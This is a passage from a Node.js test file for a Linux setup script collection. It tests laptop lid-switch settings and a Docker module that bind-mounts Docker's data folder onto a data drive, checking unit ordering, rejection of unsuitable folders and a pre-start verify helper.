    assert.ok(inc.indexOf("sell-input.kdl") > inc.indexOf("./cfg/input.kdl"));
});

test("laptop: the docked choice made in the shell is kept (audit 12 D1#2)", () => {
    const etc = fs.mkdtempSync(path.join(os.tmpdir(), "hd-lid-")), f = path.join(etc, "systemd/logind.conf.d/zz-hoangducdt-lid.conf");
    try {
        const go = () => spawnSync("bash", ["-c", 'dry() { return 1; }; info() { :; }; warn() { :; }; soft_fail() { :; }; root_write() { cat; }; busctl() { echo; }; . "$T_ROOT/modules/93-laptop.sh"; main'], { encoding: "utf8", env: { ...process.env, T_ROOT: root, DOT_ETC: etc, LID_ACTION: "lock", LID_ACTION_AC: "ignore" } }).stdout;
        assert.match(go(), /^HandleLidSwitchDocked=ignore$/m);
        fs.mkdirSync(path.dirname(f), { recursive: true });
        fs.writeFileSync(f, "[Login]\nHandleLidSwitchDocked=suspend\n");
        assert.match(go(), /^HandleLidSwitchDocked=suspend$/m);
        fs.writeFileSync(f, "[Login]\nHandleLidSwitchDocked=poweroff\n");
        assert.match(go(), /^HandleLidSwitchDocked=ignore$/m);
    } finally { fs.rmSync(etc, { recursive: true, force: true }); }
});

test("docker: the data folder is mounted at Docker's usual places before the service starts; the same units as the shell's helper", () => {
    const env = { DOCKER_LIB: "/nonexistent" }, fm = 'case "$*" in *FSTYPE*) echo btrfs;; *) echo /mnt/Data;; esac';
    const out = runMod("docker", { DOCKER_DIR: "/mnt/Data/Docker/" }, { findmnt: fm }, env);
    assert.match(out, /sudo mkdir -p \/mnt\/Data\/Docker\/docker \/mnt\/Data\/Docker\/containerd/);
    assert.ok(out.indexOf("var-lib-docker.mount") > 0 && out.indexOf("var-lib-docker.mount") < out.indexOf("systemctl enable --now docker.service"), out);
    assert.match(out, /containerd\.service\.d\/zz-hoangducdt-data\.conf/);
    const plain = runMod("docker", {}, {}, env);
    assert.doesNotMatch(plain, /\.mount/);
    assert.match(plain, /systemctl enable --now docker\.service/);
    const helper = path.join(root, "..", "hoangducdt-sell", "scripts/docker-dir.sh");
    if (!fs.existsSync(helper)) return;
    const mod = fs.readFileSync(path.join(root, "modules/73-docker.sh"), "utf8"), sell = fs.readFileSync(helper, "utf8");
    assert.equal(mod.match(/^DOCKER_HEAD="(.*)"$/m)[1], sell.match(/^HEAD="(.*)"$/m)[1]);
    for (const line of ["Description=Docker data (%s)", "Type=none\\nOptions=bind,suid,dev,exec", "AssertPathExists=", ".hoangducdt-docker"]) assert.ok(mod.includes(line) && sell.includes(line), line);
});

test("docker: bad folders, a drive that is missing or cannot hold it, and data already there change nothing", () => {
    const at = (dir, findmnt, lib) => runMod("docker", { DOCKER_DIR: dir }, { findmnt }, { DOCKER_LIB: lib || "/nonexistent" });
    for (const bad of ["/", "/mnt/Data", "/etc/x", "relative", "/mnt/Data/50%", '/mnt/a"b']) assert.doesNotMatch(at(bad, "echo /mnt/Data"), /\.mount|enable --now docker/, bad);
    assert.match(at("/mnt/Data/Docker", "echo /"), /chưa gắn/);
    assert.match(at("/mnt/Data/Docker", 'case "$*" in *FSTYPE*) echo ntfs3;; *) echo /mnt/Data;; esac'), /định dạng ntfs3/);
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-docker-"));
    try {
        fs.mkdirSync(path.join(d, "docker/volumes"), { recursive: true });
        const out = at("/mnt/Data/Docker", "echo /mnt/Data", d);
        assert.match(out, /Docker đã có dữ liệu trên máy/);
        assert.doesNotMatch(out, /\.mount/);
        assert.match(out, /enable --now docker\.service/);
    } finally { fs.rmSync(d, { recursive: true }); }
});

test("dev: leaves Docker to the Docker part when both are picked, so its folder is ready before Docker first starts", () => {
    const n = s => (s.match(/systemctl enable --now docker\.service/g) || []).length;
    assert.equal(n(runMod("dev", {}, {})), 1);
    const both = runMod("dev,docker", { DOCKER_DIR: "/mnt/Data/Docker" }, { findmnt: 'case "$*" in *FSTYPE*) echo ext4;; *) echo /mnt/Data;; esac' }, { DOCKER_LIB: "/nonexistent" });
    assert.equal(n(both), 1);
    assert.ok(both.indexOf("var-lib-docker.mount") < both.indexOf("systemctl enable --now docker.service"));
});

test("docker: a parent folder that does not exist yet is not a missing drive, for Ollama too (audit 14 R3#3)", () => {
    const findmnt = 'for p; do :; done; [ -d "$p" ] || exit 1; case "$*" in *FSTYPE*) echo ext4;; *) echo /mnt/Data;; esac';
    const out = runMod("docker", { DOCKER_DIR: "/mnt/Data/Services/Docker" }, { findmnt }, { DOCKER_LIB: "/nonexistent" });
    assert.doesNotMatch(out, /chưa gắn/); assert.match(out, /var-lib-docker\.mount/);
    assert.doesNotMatch(runMod("ollama", { OLLAMA_MODELS: "/mnt/Data/Services/ollama" }, { findmnt }), /chưa gắn/);
});

test("docker: data in /var/lib/containerd or a data folder of its own is never covered (audit 14 R3#4)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-docker-")), findmnt = 'case "$*" in *FSTYPE*) echo ext4;; *) echo /mnt/Data;; esac';
    const at = () => runMod("docker", { DOCKER_DIR: "/mnt/Data/Docker" }, { findmnt }, { DOCKER_LIB: path.join(d, "lib"), DOCKER_ETC: path.join(d, "etc") });
    try {
        fs.mkdirSync(path.join(d, "lib/containerd/io"), { recursive: true });
        assert.doesNotMatch(at(), /\.mount/);
        fs.rmSync(path.join(d, "lib"), { recursive: true });
        assert.match(at(), /\.mount/);
        for (const [f, text] of [["docker/daemon.json", '{ "data-root": "/srv/docker" }'], ["containerd/config.toml", 'root = "/srv/c"\n']]) {
            fs.mkdirSync(path.join(d, "etc", path.dirname(f)), { recursive: true }); fs.writeFileSync(path.join(d, "etc", f), text);
            assert.doesNotMatch(at(), /\.mount/, f);
            fs.rmSync(path.join(d, "etc"), { recursive: true });
        }
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

test("docker: the preview lists everything when the drive is mounted by the same run (audit 14 R3#5); buildx comes along (R4#3)", () => {
    const out = runMod("drives,docker", { DRIVES: "DDDD=/mnt/OMoi", DOCKER_DIR: "/mnt/OMoi/Docker" }, { lsblk: LSBLK, findmnt: "echo /" }, { DOCKER_LIB: "/nonexistent" });
    for (const want of [/var-lib-docker\.mount/, /containerd\.service\.d\/zz-hoangducdt-data\.conf/, /usermod -aG docker/, /enable --now docker\.service/, /docker-buildx/]) assert.match(out, want);
    assert.doesNotMatch(out, /@module docker fail/);
    assert.match(fs.readFileSync(path.join(root, "packages/dev.txt"), "utf8"), /^docker-buildx$/m);
});

test("docker: new units drop the shell's old record of where Docker's data was, so a reinstall onto another folder still starts (F1″)", () => {
    const out = runMod("drives,docker", { DRIVES: "DDDD=/mnt/OMoi", DOCKER_DIR: "/mnt/OMoi/Docker" }, { lsblk: LSBLK, findmnt: "echo /" }, { DOCKER_LIB: "/nonexistent" });
    const drop = out.indexOf("rm -f -- /etc/hoangducdt/docker-dir.conf"), unit = out.indexOf("var-lib-docker.mount");
    assert.ok(drop >= 0, out);
    assert.ok(unit > drop, "the record goes before the units are written");
});

test("docker: the units ask the shell's helper to check the data folder before Docker starts, only when that helper can (F1′)", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-docker-verify-"));
    try {
        const h = path.join(d, "docker-dir");
        const units = () => spawnSync("bash", ["-c", 'root_write() { echo "== $1"; cat; }; as_root() { :; }; . "$T_ROOT/modules/73-docker.sh"; docker_units /mnt/Data/Docker'],
            { encoding: "utf8", env: { ...process.env, T_ROOT: root, NODE_TEST_CONTEXT: "1", DOCKER_HELPER: h } }).stdout;
        assert.doesNotMatch(units(), /ExecStartPre/, "no helper: no check that could never pass");
        fs.writeFileSync(h, "#!/bin/bash\n  docker-dir.sh clean\n", { mode: 0o755 });
        assert.doesNotMatch(units(), /ExecStartPre/, "an older helper without verify");
        fs.writeFileSync(h, "#!/bin/bash\n  docker-dir.sh verify           (root)\n", { mode: 0o755 });
        const out = units();
        for (const n of ["docker", "containerd"]) assert.match(out, new RegExp("== /etc/systemd/system/" + n + "\\.service\\.d/zz-hoangducdt-data\\.conf\\n(?:(?!== )[\\s\\S])*?\\[Service\\]\\nExecStartPre=/usr/lib/hoangducdt/docker-dir verify\\n"));
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
    const helper = path.join(root, "..", "hoangducdt-sell", "scripts/docker-dir.sh");
    if (fs.existsSync(helper)) assert.match(fs.readFileSync(helper, "utf8"), /\\n\\n\[Service\]\\nExecStartPre=%s verify\\n/, "the same lines as the shell's helper");
});
